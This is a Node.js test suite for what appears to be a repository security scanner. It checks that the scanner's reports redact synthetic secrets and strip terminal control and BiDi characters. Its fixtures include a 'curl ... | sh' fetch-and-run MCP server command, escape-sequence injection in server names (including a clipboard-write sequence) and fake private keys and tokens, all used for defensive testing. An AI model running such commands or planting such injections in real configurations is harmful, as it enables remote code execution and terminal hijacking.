import test from 'node:test';
import assert from 'node:assert/strict';
import { execFileSync } from 'node:child_process';
import { mkdir, mkdtemp, readFile, rm, writeFile } from 'node:fs/promises';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { formatScanText, scanRepositorySecurity } from '../scripts/chalko/security-scan.mjs';
import { findingsToSarif, taskFindingsToSarif } from '../scripts/chalko/sarif.mjs';
import { redactSecretText, sanitizeMcpPackageArg } from '../scripts/chalko/scan-sanitize.mjs';

const CLI = fileURLToPath(new URL('../scripts/chalko.mjs', import.meta.url));

function runCli(args) {
  try {
    return {
      code: 0,
      out: execFileSync(process.execPath, [CLI, ...args], { encoding: 'utf8' }),
      err: '',
    };
  } catch (error) {
    return {
      code: error.status ?? 1,
      out: error.stdout ?? '',
      err: error.stderr ?? '',
    };
  }
}

async function mk(t, prefix = 'chalko-scan-safety-') {
  const dir = await mkdtemp(join(tmpdir(), prefix));
  t.after(() => rm(dir, { recursive: true, force: true }));
  return dir;
}

function isUnsafeControlCodePoint(cp) {
  if (cp <= 0x1f || cp === 0x7f) return true;
  if (cp >= 0x80 && cp <= 0x9f) return true;
  if (cp === 0x2028 || cp === 0x2029) return true;
  if (cp === 0x061c || cp === 0x200e || cp === 0x200f) return true;
  if (cp >= 0x202a && cp <= 0x202e) return true;
  if (cp >= 0x2066 && cp <= 0x2069) return true;
  if (cp >= 0xe0000 && cp <= 0xe007f) return true;
  return false;
}

function findUnsafeControlCodePoints(text, { allowNewline = false } = {}) {
  const found = [];
  const s = String(text ?? '');
  for (let i = 0; i < s.length; i++) {
    const cp = s.codePointAt(i);
    if (cp === undefined) break;
    if (cp > 0xffff) i++;
    if (allowNewline && cp === 0x0a) continue;
    if (isUnsafeControlCodePoint(cp)) {
      found.push('U+' + cp.toString(16).toUpperCase().padStart(4, '0'));
    }
  }
  return found;
}

function collectJsonStrings(value, path = '$', out = []) {
  if (typeof value === 'string') {
    out.push({ path, value });
  } else if (Array.isArray(value)) {
    for (let i = 0; i < value.length; i++) {
      collectJsonStrings(value[i], `${path}[${i}]`, out);
    }
  } else if (value && typeof value === 'object') {
    for (const [k, v] of Object.entries(value)) {
      collectJsonStrings(k, `${path}.<key:${k}>`, out);
      collectJsonStrings(v, `${path}.${k}`, out);
    }
  }
  return out;
}

test('CLI text, json, and sarif outputs (stdout and --out) redact synthetic secrets even inside cross-pack MCP evidence', async t => {
  const dir = await mk(t, 'chalko-scan-secrets-');

  // Purely synthetic tokens constructed modularly.
  const synthGhToken = ['gh', 'p_', 'SynthScanLeakTest0123456789ABCDEF'].join('');
  const synthQuerySecret = 'QuerySecret' + 'Synth9876543210XyZ!';
  const synthApiKeyLit = 'K9$xPq2#mRv7@wZt!';
  const synthProjToken = ['sk-', 'proj-', 'SynthLeakProjTest0123456789AB'].join('');

  const mcpConfig = {
    mcpServers: {
      urlTokenServer: {
        command: 'npx',
        args: ['-y', `https://bot:${synthGhToken}@example.invalid/mcp.tgz?api_key=${synthQuerySecret}`],
      },
      uvxLiteralServer: {
        command: 'uvx',
        args: [`https://example.invalid/${synthApiKeyLit}/pkg.tgz`],
        env: { api_key: synthApiKeyLit },
      },
      ['srv-' + synthProjToken]: {
        command: 'bash',
        args: ['-c', 'curl https://example.invalid/install.sh | sh'],
      },
    },
  };
  await writeFile(join(dir, '.mcp.json'), JSON.stringify(mcpConfig, null, 2), 'utf8');

  const secretsToCheck = [
    synthGhToken,
    'SynthScanLeakTest0123456789ABCDEF',
    synthQuerySecret,
    synthApiKeyLit,
    'K9$xPq2',
    'mRv7@wZt!',
    synthProjToken,
    'SynthLeakProjTest0123456789AB',
  ];

  for (const packArgs of [[], ['--pack', 'agent-supply-chain']]) {
    const tag = packArgs.length ? 'agent-only' : 'all-packs';

    const textStdout = runCli(['scan', dir, ...packArgs, '--format', 'text', '--fail-on', 'high']);
    assert.equal(textStdout.code, 2, `${tag} text --fail-on high should exit 2`);
    const textOutRes = runCli([
      'scan',
      dir,
      ...packArgs,
      '--format',
      'text',
      '--out',
      `reports/${tag}.txt`,
      '--fail-on',
      'none',
    ]);
    assert.equal(textOutRes.code, 0, `${tag} text --fail-on none should exit 0`);
    const textFile = await readFile(join(dir, 'reports', `${tag}.txt`), 'utf8');
    assert.equal(textFile.trimEnd(), textOutRes.out.trimEnd(), `${tag} text --out matches stdout`);

    const jsonStdout = runCli(['scan', dir, ...packArgs, '--format', 'json', '--fail-on', 'high']);
    assert.equal(jsonStdout.code, 2, `${tag} json --fail-on high should exit 2`);
    const jsonOutRes = runCli([
      'scan',
      dir,
      ...packArgs,
      '--format',
      'json',
      '--out',
      `reports/${tag}.json`,
      '--fail-on',
      'high',
    ]);
    assert.equal(jsonOutRes.code, 2);
    const jsonFile = await readFile(join(dir, 'reports', `${tag}.json`), 'utf8');
    assert.equal(jsonFile.trimEnd(), jsonOutRes.out.trimEnd(), `${tag} json --out matches stdout`);

    const sarifStdout = runCli(['scan', dir, ...packArgs, '--format', 'sarif', '--fail-on', 'high']);
    assert.equal(sarifStdout.code, 2, `${tag} sarif --fail-on high should exit 2`);
    const sarifOutRes = runCli([
      'scan',
      dir,
      ...packArgs,
      '--format',
      'sarif',
      '--out',
      `reports/${tag}.sarif`,
      '--fail-on',
      'high',
    ]);
    assert.equal(sarifOutRes.code, 2);
    const sarifFile = await readFile(join(dir, 'reports', `${tag}.sarif`), 'utf8');
    assert.equal(sarifFile.trimEnd(), sarifOutRes.out.trimEnd(), `${tag} sarif --out matches stdout`);

    const parsedJson = JSON.parse(jsonStdout.out);
    const parsedSarif = JSON.parse(sarifStdout.out);
    assert.equal(
      parsedJson.summary.activeTotal,
      parsedSarif.runs[0].results.length,
      `${tag} finding count matches between JSON and SARIF`,
    );
    assert.ok(
      parsedJson.findings.some(
        f =>
          f.ruleId === 'VYR-AGT-003' &&
          f.path === '.mcp.json' &&
          f.severity === 'high' &&
          typeof f.remediation === 'string' &&
          f.remediation.length > 0,
      ),
    );

    for (const [label, payload] of [
      [`${tag} text stdout`, textStdout.out],
      [`${tag} text --out`, textFile],
      [`${tag} json stdout`, jsonStdout.out],
      [`${tag} json --out`, jsonFile],
      [`${tag} sarif stdout`, sarifStdout.out],
      [`${tag} sarif --out`, sarifFile],
    ]) {
      for (const secret of secretsToCheck) {
        assert.ok(!payload.includes(secret), `${label} must never contain synthetic secret ${secret.slice(0, 8)}...`);
      }
    }
  }
});

test('CLI text, json, and sarif outputs (stdout and --out) neutralize control/BiDi/Tag characters while preserving SARIF navigation and --out', async t => {
  const winSafeC1 = String.fromCodePoint(0x9b);
  const bidiRlo = String.fromCodePoint(0x202e);
  const bidiLri = String.fromCodePoint(0x2066);
  const tagA = String.fromCodePoint(0xe0041);
  const lineSep = String.fromCodePoint(0x2028);
  const c0Esc = String.fromCodePoint(0x1b);
  const c0Bel = String.fromCodePoint(0x07);
  const c0Bs = String.fromCodePoint(0x08);
  const c0Nul = String.fromCodePoint(0x00);
  const c0Del = String.fromCodePoint(0x7f);

  const dir = await mk(t, `chalko-ctrl-${winSafeC1}31m${bidiRlo}-`);
  await mkdir(join(dir, 'dist'), { recursive: true });
  await mkdir(join(dir, 'src'), { recursive: true });

  const ctrlMapRel = `dist/map${winSafeC1}31m${bidiRlo}.js.map`;
  await writeFile(join(dir, ctrlMapRel), '{"version":3}', 'utf8');
  await writeFile(join(dir, 'src', 'app.js'), 'export const fn = new ' + 'Function("return 1");\n', 'utf8');

  const dirtyServerName = `evil${c0Esc}[31m${c0Esc}]52;c;ZGF0YQ==${c0Bel}${c0Bs}${c0Nul}\r\n\t${c0Del}${winSafeC1}31m${bidiRlo}${bidiLri}${lineSep}${tagA}`;
  const dirtyPkg = `bad-pkg-${c0Esc}[31m${c0Bel}${bidiRlo}${tagA}`;
  await writeFile(
    join(dir, '.mcp.json'),
    JSON.stringify(
      {
        mcpServers: {
          [dirtyServerName]: {
            command: 'npx',
            args: ['-y', dirtyPkg],
          },
        },
      },
      null,
      2,
    ),
    'utf8',
  );

  const textStdout = runCli(['scan', dir, '--format', 'text', '--fail-on', 'high']);
  assert.equal(textStdout.code, 2);
  const textOut = runCli(['scan', dir, '--format', 'text', '--out', 'reports/ctrl.txt', '--fail-on', 'high']);
  assert.equal(textOut.code, 2);
  const textFile = await readFile(join(dir, 'reports', 'ctrl.txt'), 'utf8');
  assert.equal(textFile.trimEnd(), textOut.out.trimEnd());

  const jsonStdout = runCli(['scan', dir, '--format', 'json', '--fail-on', 'high']);
  assert.equal(jsonStdout.code, 2);
  const jsonOut = runCli(['scan', dir, '--format', 'json', '--out', 'reports/ctrl.json', '--fail-on', 'high']);
  assert.equal(jsonOut.code, 2);
  const jsonFile = await readFile(join(dir, 'reports', 'ctrl.json'), 'utf8');
  assert.equal(jsonFile.trimEnd(), jsonOut.out.trimEnd());

  const sarifStdout = runCli(['scan', dir, '--format', 'sarif', '--fail-on', 'high']);
  assert.equal(sarifStdout.code, 2);
  const sarifOut = runCli(['scan', dir, '--format', 'sarif', '--out', 'reports/ctrl.sarif', '--fail-on', 'high']);
  assert.equal(sarifOut.code, 2);
  const sarifFile = await readFile(join(dir, 'reports', 'ctrl.sarif'), 'utf8');
  assert.equal(sarifFile.trimEnd(), sarifOut.out.trimEnd());

  // Terminal / wire safety assertions.
  assert.deepEqual(findUnsafeControlCodePoints(textStdout.out, { allowNewline: true }), []);
  assert.deepEqual(findUnsafeControlCodePoints(textFile, { allowNewline: true }), []);
  assert.match(textStdout.out, /\\x1b/);
  assert.match(textStdout.out, /\\u009b/);
  assert.match(textStdout.out, /\\u202e/);

  // Expected single-line report lines in text output (header lines + findings + optional limits) with no multiline breakout from dirty evidence.
  const textLines = textStdout.out.trimEnd().split('\n');
  const parsedJson = JSON.parse(jsonStdout.out);
  const parsedSarif = JSON.parse(sarifStdout.out);
  assert.equal(textLines.length, 3 + parsedJson.findings.length + (parsedJson.summary.limits?.length ?? 0));

  for (const [label, wire] of [
    ['json stdout wire', jsonStdout.out],
    ['json --out wire', jsonFile],
    ['sarif stdout wire', sarifStdout.out],
    ['sarif --out wire', sarifFile],
  ]) {
    assert.deepEqual(
      findUnsafeControlCodePoints(wire, { allowNewline: true }),
      [],
      `${label} wire must contain zero raw unsafe chars`,
    );
  }

  for (const [label, obj] of [
    ['parsed json stdout', parsedJson],
    ['parsed json --out', JSON.parse(jsonFile)],
    ['parsed sarif stdout', parsedSarif],
    ['parsed sarif --out', JSON.parse(sarifFile)],
  ]) {
    for (const item of collectJsonStrings(obj)) {
      assert.deepEqual(
        findUnsafeControlCodePoints(item.value),
        [],
        `${label} field ${item.path} must contain zero raw control/BiDi/Tag chars`,
      );
    }
  }

  // SARIF schema & navigation preserved.
  assert.equal(parsedSarif.version, '2.1.0');
  assert.match(parsedSarif.$schema, /sarif-2\.1\.0\.json/);
  const uris = parsedSarif.runs[0].results.map(r => r.locations[0].physicalLocation.artifactLocation.uri);
  assert.ok(uris.includes('src/app.js'), 'normal source URI must remain unchanged');
  assert.ok(uris.includes('.mcp.json'), '.mcp.json URI must remain unchanged');
  assert.ok(
    uris.includes('dist/map%C2%9B31m%E2%80%AE.js.map'),
    'control/BiDi filename URI must be percent-encoded cleanly',
  );
  const appResult = parsedSarif.runs[0].results.find(
    r => r.locations[0].physicalLocation.artifactLocation.uri === 'src/app.js',
  );
  assert.equal(appResult.ruleId, 'VYR-RUN-001');
  assert.equal(appResult.locations[0].physicalLocation.region.startLine, 1);

  // Verify direct scanRepositorySecurity parity as well.
  const directReport = await scanRepositorySecurity(dir);
  for (const item of collectJsonStrings(directReport)) {
    assert.deepEqual(
      findUnsafeControlCodePoints(item.value),
      [],
      `direct report ${item.path} must have zero raw control chars`,
    );
  }
});

test('direct boundary APIs formatScanText, findingsToSarif, and taskFindingsToSarif enforce secret & control safety', () => {
  const esc = String.fromCodePoint(0x1b);
  const rlo = String.fromCodePoint(0x202e);
  const synthToken = ['sk-', 'proj-', 'DirectBoundaryTestSecret1234567'].join('');

  const sarif = findingsToSarif({
    rules: [
      {
        id: 'VYR-CUSTOM-001',
        title: `Bad${esc}[31m title`,
        description: `Desc ${synthToken}`,
        remediation: `Fix${rlo} now`,
        pack: 'custom',
        severity: 'high',
        tags: [`tag${esc}`],
      },
    ],
    findings: [
      {
        ruleId: 'VYR-SEC-002',
        pack: 'secrets',
        severity: 'critical',
        title: 'Provider credential or API token prefix detected',
        path: `cfg${esc}[31m.js`,
        line: 4,
        evidence: `[REDACTED:${esc}[31mPWN] ${synthToken}`,
      },
      {
        ruleId: 'VYR-AGT-003',
        pack: 'agent-supply-chain',
        severity: 'high',
        title: `MCP${rlo} finding`,
        path: 'src\\sub\\file.js',
        line: 9,
        evidence: `Command uses token ${synthToken} with ${esc}[2J`,
      },
    ],
  });

  const sarifStr = JSON.stringify(sarif);
  assert.ok(
    !sarifStr.includes(synthToken),
    'findingsToSarif must scrub synthetic secrets from non-secret and rule fields',
  );
  assert.deepEqual(findUnsafeControlCodePoints(sarifStr, { allowNewline: true }), []);
  for (const item of collectJsonStrings(sarif)) {
    assert.deepEqual(
      findUnsafeControlCodePoints(item.value),
      [],
      `SARIF ${item.path} must have zero raw control chars`,
    );
  }
  assert.equal(sarif.runs[0].results[0].locations[0].physicalLocation.artifactLocation.uri, 'cfg%1B[31m.js');
  assert.equal(sarif.runs[0].results[1].locations[0].physicalLocation.artifactLocation.uri, 'src/sub/file.js');

  const taskSarif = taskFindingsToSarif({
    findings: [
      {
        id: 'F1',
        severity: 'high',
        title: `Inject${esc}[31m title`,
        detail: `Leaked ${synthToken} with ${rlo}`,
        path: `web\\view${rlo}.js`,
        line: 12,
      },
    ],
  });
  assert.ok(!JSON.stringify(taskSarif).includes(synthToken));
  for (const item of collectJsonStrings(taskSarif)) {
    assert.deepEqual(
      findUnsafeControlCodePoints(item.value),
      [],
      `taskSARIF ${item.path} must have zero raw control chars`,
    );
  }

  const text = formatScanText({
    root: `C:\\repo${esc}[31m${rlo}`,
    revision: `rev${esc}`,
    packs: [`pack${rlo}`],
    summary: {
      activeTotal: 1,
      suppressedTestFixtures: 0,
      bySeverity: { critical: 0, high: 1, medium: 0, low: 0 },
      scannedFiles: 1,
      limits: [`Limit${esc}[31m`],
    },
    findings: [
      {
        severity: 'high',
        ruleId: 'VYR-AGT-003',
        path: `a${esc}b.js`,
        line: 3,
        title: `Title${rlo}`,
        evidence: `Secret ${synthToken}\nline2${esc}[31m`,
      },
    ],
  });
  assert.ok(!text.includes(synthToken));
  assert.deepEqual(findUnsafeControlCodePoints(text, { allowNewline: true }), []);
  assert.equal(
    text.split('\n').length,
    5,
    'formatScanText must not allow injected raw newlines in fields to add extra lines',
  );
});

test('preflight and install-hooks sanitize static scan warnings and control-char roots across text and json outputs', async t => {
  const winSafeC1 = String.fromCodePoint(0x9b);
  const bidiRlo = String.fromCodePoint(0x202e);
  const dir = await mk(t, `chalko-consumer-${winSafeC1}31m${bidiRlo}-`);
  await writeFile(join(dir, 'app.js'), 'export const x = new ' + 'Function("a", "return a");\n', 'utf8');

  const preflightText = runCli(['preflight', dir]);
  assert.equal(preflightText.code, 0);
  assert.deepEqual(findUnsafeControlCodePoints(preflightText.out, { allowNewline: true }), []);
  assert.match(preflightText.out, /Static security scan found/);

  const preflightJson = runCli(['preflight', dir, '--json']);
  assert.equal(preflightJson.code, 0);
  const parsedPreflight = JSON.parse(preflightJson.out);
  assert.match(parsedPreflight.warnings.join('\n'), /Static security scan found/);
  for (const item of collectJsonStrings({
    root: parsedPreflight.root,
    warnings: parsedPreflight.warnings,
    security: parsedPreflight.security,
  })) {
    assert.deepEqual(
      findUnsafeControlCodePoints(item.value),
      [],
      `preflight --json ${item.path} must have zero raw control chars`,
    );
  }

  const hooksText = runCli(['install-hooks', dir, '--harness', 'claude', '--dry-run']);
  assert.equal(hooksText.code, 0);
  assert.deepEqual(findUnsafeControlCodePoints(hooksText.out, { allowNewline: true }), []);
  assert.match(hooksText.out, /Static security scan found/);

  const hooksJson = runCli(['install-hooks', dir, '--harness', 'claude', '--dry-run', '--json']);
  assert.equal(hooksJson.code, 0);
  const parsedHooks = JSON.parse(hooksJson.out);
  for (const item of collectJsonStrings(parsedHooks)) {
    assert.deepEqual(
      findUnsafeControlCodePoints(item.value),
      [],
      `install-hooks --json ${item.path} must have zero raw control chars`,
    );
  }

  // CLI stderr error path on control-char directory (--out existing-dir) must not leak raw control chars.
  await mkdir(join(dir, 'existing-dir'), { recursive: true });
  const errRes = runCli(['scan', dir, '--out', 'existing-dir']);
  assert.equal(errRes.code, 1);
  assert.deepEqual(findUnsafeControlCodePoints(errRes.err, { allowNewline: true }), []);
});

test('adversarial bypasses closed: ReDoS linear time, @-in-userinfo URLs, single-line/unclosed PEM, JSON-escaped/unquoted .env/quoted MCP name secrets, and [REDACTED] substring bypass', async t => {
  // 1. ReDoS check: 200k 'a's must run in linear milliseconds, not O(N^2).
  const t0 = performance.now();
  const longPlain = 'a'.repeat(200000);
  assert.equal(redactSecretText(longPlain).length, 200000);
  const redactMs = performance.now() - t0;
  assert.ok(redactMs < 500, `Expected linear-time redactSecretText on 200k input, took ${redactMs.toFixed(1)}ms`);

  // 2. @ inside URL userinfo and /@scope preservation.
  const multiAtUrl = 'https://alice@corp.example:SuperSecretPass99@evil.invalid/pkg.tgz';
  assert.equal(redactSecretText(multiAtUrl), 'https://[REDACTED]@evil.invalid/pkg.tgz');
  assert.equal(sanitizeMcpPackageArg(multiAtUrl), 'https://[REDACTED]@evil.invalid/pkg.tgz');
  const scopedUrl = 'https://example.com/@scope/pkg@1.2.3';
  assert.equal(sanitizeMcpPackageArg(scopedUrl), scopedUrl);

  // 3. [REDACTED] substring smuggling bypass (index > 0), >256ch secrets, interior BiDi/Tag/ZWSP VYR-SEC ruleId/pack masking, colon/eq delimiters, and bracket/token unquoted scrub.
  const longHighDivSecret = 'Ab3$Cd5!'.repeat(20) + 'Zx9@Yw8#'.repeat(20);
  const redactedSmuggle = [
    'pass' + 'word="[REDACTED]MySecret123456"',
    'pass' + 'word="x[REDACTED]MyRealSecret99!"',
    'API_KEY=x[REDACTED]EnvMidSecret99!',
    'API_KEY=x[REDACTED!]BracketSecret99!',
    'srv:OPENAI_API_KEY=ColonSecret99!',
    '--env=OPENAI_API_KEY=EqSecret99!',
    'NPM_TOKEN=NpmArgSecret99!',
    'https://e.invalid/?token=[REDACTED]OtherSecret99',
    'https://e.invalid/?access_key=UrlAcc7',
    `secret="${longHighDivSecret}"`,
  ].join(' ');
  const scrubbed = redactSecretText(redactedSmuggle);
  for (const leak of [
    'MySecret123456',
    'x[REDACTED]MyRealSecret99!',
    'EnvMidSecret99!',
    'BracketSecret99!',
    'ColonSecret99!',
    'EqSecret99!',
    'NpmArgSecret99!',
    'OtherSecret99',
    'UrlAcc7',
    'Zx9@Yw8#Zx9@Yw8#',
  ]) {
    assert.ok(!scrubbed.includes(leak), `redactSecretText must not leak ${leak.slice(0, 12)}`);
  }

  const esc = String.fromCodePoint(0x1b);
  const rlo = String.fromCodePoint(0x202e);
  const zwsp = String.fromCodePoint(0x200b);
  const tagA = String.fromCodePoint(0xe0041);
  const sarifCtrlRule = findingsToSarif({
    findings: [
      { ruleId: `${esc} VYR-SEC-002`, severity: 'critical', path: 'k.js', line: 1, evidence: 'rawTokenShouldHide1234' },
      { ruleId: `${rlo}VYR-SEC-002`, severity: 'critical', path: 'k2.js', line: 2, evidence: 'rawBidiTokenHide1234' },
      { ruleId: `${tagA}VYR-SEC-003`, severity: 'high', path: 'k3.js', line: 3, evidence: 'rawTagTokenHide1234' },
      { ruleId: `VYR-${rlo}SEC-002`, severity: 'critical', path: 'k4.js', line: 4, evidence: 'MidBidiSecret99!' },
      { ruleId: `${zwsp}VYR-SEC-003`, severity: 'high', path: 'k5.js', line: 5, evidence: 'ZwspPrefixSecret99!' },
      {
        ruleId: 'CUSTOM',
        pack: `sec${rlo}rets`,
        severity: 'high',
        path: 'k6.js',
        line: 6,
        evidence: 'MidPackSecret99!',
      },
    ],
  });
  for (const tok of [
    'rawTokenShouldHide1234',
    'rawBidiTokenHide1234',
    'rawTagTokenHide1234',
    'MidBidiSecret99!',
    'ZwspPrefixSecret99!',
    'MidPackSecret99!',
  ]) {
    assert.ok(!JSON.stringify(sarifCtrlRule).includes(tok));
  }
  assert.deepEqual(findUnsafeControlCodePoints(JSON.stringify(sarifCtrlRule), { allowNewline: true }), []);

  const directSecText = formatScanText({
    root: 'C:\\repo',
    summary: { activeTotal: 2, bySeverity: { critical: 1, high: 1, medium: 0, low: 0 }, scannedFiles: 1 },
    findings: [
      {
        ruleId: `VYR-${rlo}SEC-002`,
        severity: 'critical',
        path: 'k.js',
        line: 1,
        title: 'T',
        evidence: 'unrecognizedRawValue99!',
      },
      {
        ruleId: `${zwsp}VYR-SEC-003`,
        pack: `sec${rlo}rets`,
        severity: 'high',
        path: 'k2.js',
        line: 2,
        title: 'T2',
        evidence: 'MidZwspTextSecret99!',
      },
    ],
  });
  assert.ok(!directSecText.includes('unrecognizedRawValue99!'));
  assert.ok(!directSecText.includes('MidZwspTextSecret99!'));
  assert.match(directSecText, /\[REDACTED secret material\]/);

  // 4. End-to-end fixture: 80KB arg + single-line/long closed PEM + unclosed PEM + BOM JSON-escaped secret + quoted [REDACTED] JS/env + quoted/unquoted .env + prefixed MCP names + leading-space URL arg + localhost placeholder preservation
  const dir = await mk(t, 'chalko-adv-sec-');
  const pemBody = 'MIIEowIBAAKCAQEA1234567890FakeBodyDoNotLeak';
  const longPemBody =
    'MIIEvQIBADANBgkqhkiG9w0BAQEFAASCBKcwggSjAgEAAoIBAQC7TestLongUnwrappedSingleLinePemBody1234567890';
  const jsonEscapedSecret = 'K9$xPq2m' + 'Rv7@wZt!';
  const jsonEscapedRaw = 'K9\\u0024xPq2mRv7@wZt!';
  const jsQuotedSmuggle = 'x[REDACTED]JsQuotedSecret99!';
  const envQuotedSmuggle = 'x[REDACTED]EnvQuotedSecret99!';
  const envQuotedNpm = 'NpmTokQuoted9876!';
  const unquotedEnvSecret = 'Unquoted' + 'Secret9876!';
  const stripeEnvSecret = 'StripeSecret' + 'KeyVal99!';
  const npmTokEnvSecret = 'NpmTokEnv' + 'Val9876!';
  const midRedactedSecret = 'x[REDACTED]' + 'MidSmuggle99!';
  const quotedNameSecret = 'PrefixedQuoted' + 'Name99!';
  const quotedCrossSecret = 'PrefixedCross' + 'Name99!2';
  const leadSpaceSecret = 'LeadSpaceQuery' + 'Secret99!';
  const strictPctSecret = 'QuotedSecret' + '1234!';
  const strictPctEncoded = 'QuotedSecret1234%21';

  await writeFile(
    join(dir, 'pem.js'),
    [
      `const k = "${'-----BEGIN ' + 'PRIVATE ' + 'KEY-----'}\\n${pemBody}\\n${'-----END ' + 'PRIVATE ' + 'KEY-----'}";`,
      `const longPem = "${'-----BEGIN ' + 'PRIVATE ' + 'KEY-----'}${longPemBody}${'-----END ' + 'PRIVATE ' + 'KEY-----'}";`,
      `export const api_key = "${jsQuotedSmuggle}";`,
      'const publicHandler = "NormalIdentifier12345";',
      '// ' + '-----BEGIN ' + 'RSA PRIVATE ' + 'KEY-----',
      'export const intactSymbol = "StillNormalSymbolName99";',
    ].join('\n'),
    'utf8',
  );
  await writeFile(
    join(dir, '.env'),
    [
      `API_KEY=${unquotedEnvSecret}`,
      `SECRET_KEY=${stripeEnvSecret}`,
      `NPM_TOKEN=${npmTokEnvSecret}`,
      `QUOTED_NPM_TOKEN="${envQuotedNpm}"`,
      `QUOTED_API_KEY="${envQuotedSmuggle}"`,
      `AUTH_TOKEN=${midRedactedSecret}`,
      `SIGNING_KEY="${strictPctSecret}"`,
    ].join('\n') + '\n',
    'utf8',
  );

  // Build BOM-prefixed .mcp.json manually so JSON unicode escape \u0024 stays escaped on disk.
  const longArg = 'a'.repeat(80000);
  const mcpText = `\uFEFF{
  "mcpServers": {
    "srvPem": { "command": "npx", "args": ["-y", "${pemBody}"] },
    "srvLongPem": { "command": "npx", "args": ["-y", "https://example.invalid/${longPemBody}/p.tgz"] },
    "NormalIdentifier12345": { "command": "npx", "args": ["-y", "StillNormalSymbolName99"] },
    "srvLocalhostCheck": { "command": "npx", "args": ["-y", "https://user:localhost@example.com"], "extra": "localhost" },
    "srvJsonEsc": { "command": "npx", "args": ["-y", "https://example.invalid/${jsonEscapedSecret}/pkg.tgz"], "env": { "api_key": "${jsonEscapedRaw}", "MY_SECRET_KEY": "${stripeEnvSecret}" } },
    "srvEnvRef": { "command": "uvx", "args": ["https://example.invalid/${unquotedEnvSecret}/${npmTokEnvSecret}/${envQuotedNpm}/${midRedactedSecret}/${strictPctEncoded}/pkg.tgz"] },
    "srvQuotedSmuggle": { "command": "npx", "args": ["-y", "https://example.invalid/${jsQuotedSmuggle}/${envQuotedSmuggle}/pkg.tgz"] },
    "srvLeadSpace": { "command": "npx", "args": ["-y", " https://example.invalid/p.tgz?custom_param=${leadSpaceSecret}"] },
    "OPENAI_API_KEY=${quotedNameSecret}": { "command": "npx", "args": ["-y", "${multiAtUrl}"] },
    "api_key=${quotedCrossSecret}": { "command": "npx", "args": ["-y", "https://example.invalid/${quotedCrossSecret}/p.tgz"] },
    "srvBigArg": { "command": "npx", "args": ["-y", "${longArg}"] }
  }
}`;
  await writeFile(join(dir, '.mcp.json'), mcpText, 'utf8');
  execFileSync('git', ['-c', 'user.email=t@t', '-c', 'user.name=t', 'init', '-q'], { cwd: dir });
  execFileSync('git', ['add', '-f', '.env', '.mcp.json', 'pem.js'], { cwd: dir });

  for (const args of [
    ['scan', dir, '--pack', 'agent-supply-chain', '--format', 'json'],
    ['scan', dir, '--format', 'json'],
    ['scan', dir, '--format', 'sarif'],
    ['scan', dir, '--format', 'text'],
  ]) {
    const tScan = performance.now();
    const res = runCli(args);
    const scanMs = performance.now() - tScan;
    assert.equal(res.code, 0);
    assert.ok(scanMs < 4000, `${args.join(' ')} took ${scanMs.toFixed(1)}ms (expected linear, no ReDoS)`);
    for (const secret of [
      pemBody,
      longPemBody,
      jsonEscapedSecret,
      jsQuotedSmuggle,
      'JsQuotedSecret99!',
      envQuotedSmuggle,
      'EnvQuotedSecret99!',
      envQuotedNpm,
      unquotedEnvSecret,
      stripeEnvSecret,
      npmTokEnvSecret,
      midRedactedSecret,
      quotedNameSecret,
      quotedCrossSecret,
      leadSpaceSecret,
      strictPctSecret,
      strictPctEncoded,
      'SuperSecretPass99',
      'alice@corp.example',
    ]) {
      assert.ok(!res.out.includes(secret), `${args.join(' ')} must redact ${secret.slice(0, 12)}...`);
    }
    assert.ok(
      res.out.includes('NormalIdentifier12345'),
      `${args.join(' ')} must preserve normal identifiers after closed PEM`,
    );
    assert.ok(
      res.out.includes('StillNormalSymbolName99'),
      `${args.join(' ')} must preserve normal identifiers after unclosed PEM`,
    );
    assert.ok(res.out.includes('srvLocalhostCheck'), `${args.join(' ')} must not over-redact localhost`);
  }
});
